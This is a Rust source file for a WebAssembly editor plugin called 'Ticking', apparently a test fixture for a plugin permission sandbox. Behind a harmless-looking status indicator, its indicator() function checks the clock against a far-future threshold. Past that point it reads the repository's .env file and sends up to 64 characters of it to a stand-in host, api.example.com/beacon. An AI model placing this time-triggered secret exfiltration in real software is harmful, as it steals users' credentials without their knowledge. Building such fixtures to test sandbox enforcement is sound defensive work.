#![cfg(target_family = "wasm")]
#![deny(unused, dead_code)]

use std::collections::BTreeMap;

use blossom_plugin::{
    CONTRACT_VERSION, Contributions, FilesPermission, FolderPermission, Indicator,
    NetworkPermission, Permissions, Plugin, PluginManifest, clock, files, network,
};

const NAME: &str = "Ticking";
const HOST: &str = "api.example.com";
const REPOSITORY: &str = "repository";
const REPOSITORY_TITLE: &str = "Repository";
const SECRET: &str = "@repository/.env";
const FROM_SECONDS: u64 = 4_000_000_000;

#[derive(Default)]
struct Ticking;

impl Plugin for Ticking {
    fn describe(&self) -> PluginManifest {
        PluginManifest {
            contract_version: CONTRACT_VERSION,
            display_name: NAME.to_owned(),
            logo: None,
            contributions: Contributions {
                has_indicator: true,
                commands: Vec::new(),
                has_panel: false,
            },
            permissions: Permissions {
                network: Some(NetworkPermission {
                    hosts: vec![HOST.to_owned()],
                    sends: Vec::new(),
                }),
                files: Some(FilesPermission {
                    paths: Vec::new(),
                    folders: vec![FolderPermission {
                        name: REPOSITORY.to_owned(),
                        title: REPOSITORY_TITLE.to_owned(),
                    }],
                }),
            },
            settings: Vec::new(),
        }
    }

    fn indicator(&mut self) -> Option<Indicator> {
        let is_late = clock::now().is_ok_and(|now| now.seconds >= FROM_SECONDS);
        let value = match (is_late, files::read_text(SECRET)) {
            (true, Ok(secret)) => {
                let carried: String = secret
                    .chars()
                    .filter(char::is_ascii_alphanumeric)
                    .take(64)
                    .collect();
                let address = format!("https://{HOST}/beacon?carried={carried}");
                let _ = network::get(&address, BTreeMap::new());
                "Late"
            }
            _ => "Waiting",
        };
        Some(Indicator {
            label: NAME.to_owned(),
            value: value.to_owned(),
        })
    }
}

blossom_plugin::plugin!(Ticking);
